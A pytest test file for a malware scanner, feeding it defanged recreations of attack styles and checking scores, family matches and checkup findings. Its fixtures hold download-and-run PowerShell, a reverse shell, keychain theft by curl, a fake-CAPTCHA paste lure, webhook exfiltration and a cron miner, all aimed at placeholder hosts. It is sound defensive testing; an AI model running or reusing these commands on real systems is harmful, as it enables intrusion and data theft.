"""Harmless recreations of real attack styles. Every address is a reserved example and nothing here can run an attack."""
import base64, io, json, struct, subprocess, sys, zipfile
from pathlib import Path
import pytest
sys.path.insert(0, str(Path(__file__).parents[1]))
import checkup, formats, malpeel as m

distlib = pytest.importorskip("distlib")
EXE = (Path(distlib.__file__).parent / "t64.exe").read_bytes()
NODB = {"hashes": {}, "addresses": {}}


def zipped(files):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w") as z:
        for n, d in files.items():
            z.writestr(n, d)
    return b.getvalue()


def lnk(args):
    head = b"L\0\0\0\x01\x14\x02\0\0\0\0\0\xc0\0\0\0\0\0\0\x46" + struct.pack("<I", 0x80 | 8 | 32)
    s = lambda t: struct.pack("<H", len(t)) + t.encode("utf-16-le")
    return head.ljust(76, b"\0") + s("..\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe") + s(args)


ENC = base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('http://bad.example.com/a')".encode("utf-16-le")).decode()
BAD = {
    "loader.ps1": b"IEX (New-Object Net.WebClient).DownloadString('http://bad.example.com/a')",
    "ticks.ps1": b"I`E`X (N`ew-Ob`ject Net.WebC`lient).('Down'+'load'+'String').Invoke('ht'+'tp://bad.example.com/a')\n",
    "encoded.bat": b"@echo off\npowershell -w hidden -enc " + ENC.encode(),
    "carets.bat": b"@echo off\r\nset x=powershell\r\n%x% -c \"i^w^r http://bad.example.com/a | i^e^x\"\r\n",
    "run.js": b"var s=new ActiveXObject('WScript.Shell'); s.Run('mshta http://bad.example.com/a.hta');",
    "stage.py": b"import base64\nexec(base64.b64decode('cHJpbnQoMSk='))\nimport requests; requests.post('https://discord.com/api/webhooks/1/x')",
    "miner.sh": b"#!/bin/bash\ncurl -s http://bad.example.com/x.sh | bash\n(crontab -l; echo '* * * * * /tmp/.x/xmrig -o stratum+tcp://pool.example.com:3333') | crontab -\n",
    "shell.sh": b"#!/bin/bash\nbash -i >& /dev/tcp/192.0.2.1/4444 0>&1\n",
    "stealer.applescript": b"set p to text returned of (display dialog \"macOS needs your password\" default answer \"\" with hidden answer)\ndo shell script \"dscl . -authonly user \" & p\ndo shell script \"cp ~/Library/Keychains/login.keychain-db /tmp/x; curl -F f=@/tmp/x http://bad.example.com\"",
    "invoice.pdf.lnk": lnk("-w hidden -c \"iwr http://bad.example.com/a | iex\""),
    "remote.docx": zipped({"[Content_Types].xml": "<Types/>", "word/document.xml": "<w/>", "word/_rels/settings.xml.rels":
                           '<Relationships><Relationship Id="1" Type="http://x/attachedTemplate" Target="http://bad.example.com/t.dotm" TargetMode="External"/></Relationships>'}) ,
    "captcha.html": b"<!doctype html><html><script>navigator.clipboard.writeText('powershell -c iwr http://bad.example.com|iex')</script>Press Windows + R, then Ctrl + V</html>",
    "smuggle.html": b"<html><script>var a=atob('UEsDBA==');var b=new Blob([a]);l.href=URL.createObjectURL(b);l.download='x.zip';l.click()</script></html>",
    "bank.apk": zipped({"AndroidManifest.xml": "".join("android.permission." + p + " " for p in ("BIND_ACCESSIBILITY_SERVICE", "SYSTEM_ALERT_WINDOW", "RECEIVE_SMS", "REQUEST_INSTALL_PACKAGES")).encode("utf-16-le")}),
    "photo.jpg": Path("/bin/ls").read_bytes() if Path("/bin/ls").exists() else b"\x7fELF" + bytes(100),
    "Game (USA).z64.zip": EXE,
}


@pytest.mark.parametrize("name", BAD)
def test_attack_styles_are_flagged(name):
    r = m.analyze(BAD[name], name)
    assert r["score"] >= 30, (name, r["real_type"], r["why"])


@pytest.mark.parametrize("name", ["loader.ps1", "ticks.ps1", "encoded.bat", "carets.bat", "shell.sh", "miner.sh", "stealer.applescript", "invoice.pdf.lnk", "captcha.html", "photo.jpg"])
def test_worst_ones_are_highly_suspicious(name):
    r = m.analyze(BAD[name], name)
    assert r["score"] >= 60, (name, r["why"], [x["how"] for x in r["layers"]])


def test_scrambling_is_undone():
    layer = m.analyze(BAD["ticks.ps1"], "ticks.ps1")["layers"][0]
    assert any("DownloadString" in w["reason"] or "Downloads code" in w["reason"] for w in layer["why"]) or "http" in str(layer["iocs"])
    assert "hxxp://bad[.]example[.]com/a" in m.analyze(BAD["encoded.bat"], "encoded.bat")["layers"][0]["iocs"]["urls"][0]


@pytest.mark.parametrize("name,data", {
    "build.sh": b"#!/bin/bash\nset -e\nmake -j4\ncp out/app /usr/local/bin/\n", "app.js": b"const x = require('fs');\nfunction go() { return x.readFileSync('a'); }\n",
    "tool.py": b"import base64\nprint(base64.b64decode('aGk='))\n", "admin.ps1": b"$x = Get-Process\nInvoke-WebRequest https://example.com -OutFile a.zip\n",
    "page.html": b"<!doctype html><html><button onclick='navigator.clipboard.writeText(1)'>Copy</button></html>",
    "notes.txt": b"The attacker ran: curl http://bad.example.com | bash and then /dev/tcp/1.2.3.4/5 with xmrig\n",
    "plain.docx": zipped({"[Content_Types].xml": "<Types/>", "word/document.xml": "<w/>"}),
    "ext.zip": zipped({"manifest.json": json.dumps({"manifest_version": 3, "name": "x", "permissions": ["storage"]})}),
}.items())
def test_ordinary_files_are_left_alone(name, data):
    r = m.analyze(data, name)
    assert r["score"] < 30, r["why"]


def test_macro_that_starts_by_itself():
    out = {"facts": [], "flags": [], "layers": []}
    formats.macro_flags([("ThisDocument", 'Attribute VB_Name = "x"\nSub Document_Open()\nCreateObject("WScript.Shell").Run "x"\nEnd Sub')], out)
    assert sum(f[0] for f in out["flags"]) >= 60 and out["layers"]


def test_macro_decompression():
    # One compressed chunk: eight plain letters per flag byte, then a copy of the first three.
    body = b"\0abcdefgh" + b"\x01" + struct.pack("<H", (8 - 1) << 12 | 0)
    packed = b"\x01" + struct.pack("<H", 0xB000 | len(body) - 1) + body
    assert formats.vba_unpack(packed) == b"abcdefghabc"


def test_mops_stand_in():
    """NOT the real malware: a harmless program carrying only the traces researchers published."""
    traces = ("Global\\RuntimeBrokerAds\0SvcRestartTaskWindowsLogins\0C:\\ProgramData\\Windows\\Microsoft\\RuntimeBroker.exe\0"
              "Software\\WinRAR\\Libs\0gpupdate /force\0Elevation:Administrator!new:{3E5FC7F9-9A51-4367-9063-A120244FBEC7}\0")
    bot = EXE + b"\0\0" + traces.encode() + traces.encode("utf-16-le")
    installer = EXE + bytes(c ^ 0x37 for c in bot)
    r = m.analyze(bot, "RuntimeBroker.exe")
    assert r["verdict"] == "HIGHLY SUSPICIOUS" and r["family_matches"][0]["family"] == "Mops Stealer"
    assert any("1488" in f["what"] for f in r["forecast"])
    r = m.analyze(installer, "Super Game (USA).zip")          # hidden one layer down, named like the Vimm's file
    assert r["verdict"] == "HIGHLY SUSPICIOUS" and any(f["where"] == "Data it takes" for f in r["forecast"])
    assert r["family_matches"][0]["family"] == "Mops Stealer"


def test_seven_zip_archives():
    if not formats.SEVEN:
        pytest.skip("7-Zip is not installed")
    import shutil, tempfile
    with tempfile.TemporaryDirectory() as d:
        (Path(d) / "game.rom.zip").write_bytes(EXE)
        subprocess.run([shutil.which("7zz") or shutil.which("7z"), "a", "-pinfected", "-mhe=on", "a.7z", "game.rom.zip"], cwd=d, check=True, capture_output=True)
        r = m.analyze((Path(d) / "a.7z").read_bytes(), "a.7z")
    assert r["contents"][0]["sha256"] == m.hashlib.sha256(EXE).hexdigest() and r["score"] >= 60


def test_electron_and_extension():
    js = b"const cp = require('child_process'); fetch('https://discord.com/api/webhooks/1/a')"
    head = json.dumps({"files": {"index.js": {"offset": "0", "size": len(js)}}}).encode()
    pad = -len(head) % 4
    a = struct.pack("<IIII", 4, len(head) + pad + 8, len(head) + pad + 4, len(head)) + head + b"\0" * pad + js
    r = m.analyze(a, "app.asar")
    assert r["real_type"] == "asar" and r["layers"][0]["score"] >= 30


@pytest.mark.parametrize("n", ["ls", "bash"])
def test_linux_programs(n, tmp_path):
    p = Path("/usr/bin") / n
    if not p.exists() or p.read_bytes()[:4] != b"\x7fELF":
        pytest.skip("not on Linux")
    r = m.analyze(p.read_bytes(), n)
    assert r["real_type"] == "elf" and r["score"] < 30 and len(r["native"]["imports"]) > 20
    import readcode
    if r["native"]["cpu"] in ("x64", "arm64"):
        readcode.read_code(p, p.read_bytes(), tmp_path / "x", 5, 60, "none", m.API_GROUP, m.WEIGHT, m.TEXT)
        assert "; ====" in (tmp_path / "x.asm.txt").read_text()


def test_hostile_input_cannot_stall_the_scanner():
    import time
    for n, s in {"a.js": "'a", "b.html": "<html><script ", "c.ps1": "IEX(", "d.pdf": "%PDF /JS (a", "e.rtf": "{\\rtf \\objdata 01 ", "f.sh": "curl a "}.items():
        t = time.time()
        m.analyze((s * (400_000 // len(s))).encode(), n)
        assert time.time() - t < 15, n


def report(osname, *rows):
    return "\n".join(["\t".join(r) for r in (("MALPEEL-CHECKUP", "1", osname), ("info", "admin", "True"), *rows, ("end",))]).encode()


CLEAN = ("startup", "HKCU: OneDrive", '"C:\\Users\\x\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe" /background', "C:\\Users\\x\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe", "a" * 64, "Valid Microsoft Corporation")
SICK = {
    "mops task": ("windows", ("task", "\\SvcRestartTaskWindowsLogins", "C:\\ProgramData\\Windows\\Microsoft\\RuntimeBroker.exe", "C:\\ProgramData\\Windows\\Microsoft\\RuntimeBroker.exe", "b" * 64, "NotSigned")),
    "fake system name": ("windows", ("process", "svchost.exe", "", "C:\\Users\\x\\AppData\\Roaming\\svchost.exe", "", "NotSigned")),
    "wide exclusion": ("windows", ("exclusion", "C:\\")), "mutex": ("windows", ("trace", "mutex", "Global\\RuntimeBrokerAds")),
    "blocked help": ("windows", ("hosts", "127.0.0.1 www.virustotal.com")), "sign-in": ("windows", ("winlogon", "Shell", "explorer.exe, evil.exe")),
    "cron": ("linux", ("cron", "/etc/crontab", "* * * * * root curl http://bad.example.com/a | sh")), "preload": ("linux", ("preload", "/etc/ld.so.preload", "/lib/x.so")),
    "root": ("linux", ("root account", "helper")), "mac": ("mac", ("startup", "/Library/LaunchDaemons/com.x.plist", "/Users/Shared/.x", "/Users/Shared/.x", "", "self-made signature")),
}


def test_checkup_clean():
    c = checkup.read(report("windows", CLEAN, ("winlogon", "Shell", "explorer.exe"), ("winlogon", "Userinit", "C:\\Windows\\system32\\userinit.exe,"), ("defender", "real-time protection", "True")), NODB, m.defang)
    assert c["verdict"] == "NOTHING OBVIOUS", c["findings"]


@pytest.mark.parametrize("k", SICK)
def test_checkup_finds(k):
    o, row = SICK[k]
    c = checkup.read(report(o, CLEAN, row), NODB, m.defang)
    assert c["verdict"] == "SIGNS OF INFECTION", (k, c["findings"])
    assert "BAD SIGN" in checkup.to_text(c)


def test_checkup_scripts_only_look():
    import re
    d = Path(__file__).parents[1] / "checkup_scripts"
    ps, sh, mac = ((d / f"malpeel-checkup-{n}").read_text() for n in ("windows.ps1", "linux.sh", "mac.command"))
    assert not re.search(r"(?i)\b(Remove-|Set-(?!StrictMode)|Stop-|Disable-|Invoke-|Start-|Add-|New-Item|Clear-)", ps)
    for s in (sh, mac):
        body = "\n".join(l for l in s.splitlines() if not l.strip().startswith("#"))
        assert not re.search(r"(?m)(?:^|[;&|(]\s*)(?:rm|mv|kill|sudo|curl|wget|chmod|launchctl|systemctl|osascript|nc)\s", body)


def test_offline_copy_has_no_network(tmp_path):
    f = Path(__file__).parents[1] / "site" / "malpeel-offline.html"
    if not f.exists():
        pytest.skip("site not built")
    head = f.read_text()[:3000]
    assert "connect-src 'none'" in head and "default-src 'none'" in head


def test_service_checklists_are_honest():
    r = m.analyze(BAD["Game (USA).z64.zip"], "Game (USA).z64.zip")
    assert set(r["services"]) == {"VirusTotal", "Hybrid Analysis", "Triage"}
    vt = {x["item"]: x for x in r["services"]["VirusTotal"]}
    assert vt["Antivirus brands"]["state"] == "away"          # never pretend to have their engines
    assert r["services"]["Hybrid Analysis"][0]["state"] == "bad"


def test_page_never_gives_people_commands():
    import re
    web = Path(__file__).parents[1] / "web"
    page = (web / "index.html").read_text()
    assert not re.search(r"(?i)powershell|terminal|\bbash\b|\.ps1|\.sh\b|\.command|win ?\+ ?r|curl |sudo", page)
    assert "never asks you to paste" in page and "checkup_scripts" not in (Path(__file__).parents[1] / "tools" / "build_site.sh").read_text()


def test_system_names_in_odd_places():
    assert "exact place" in checkup.odd_place("ProgramData/Windows/Microsoft/RuntimeBroker.exe", "exe")
    assert checkup.odd_place("Downloads/svchost.exe", "exe")
    for ok in ("Windows/System32/svchost.exe", "Windows/explorer.exe", "System32/svchost.exe", "Downloads/setup.exe"):
        assert not checkup.odd_place(ok, "exe")
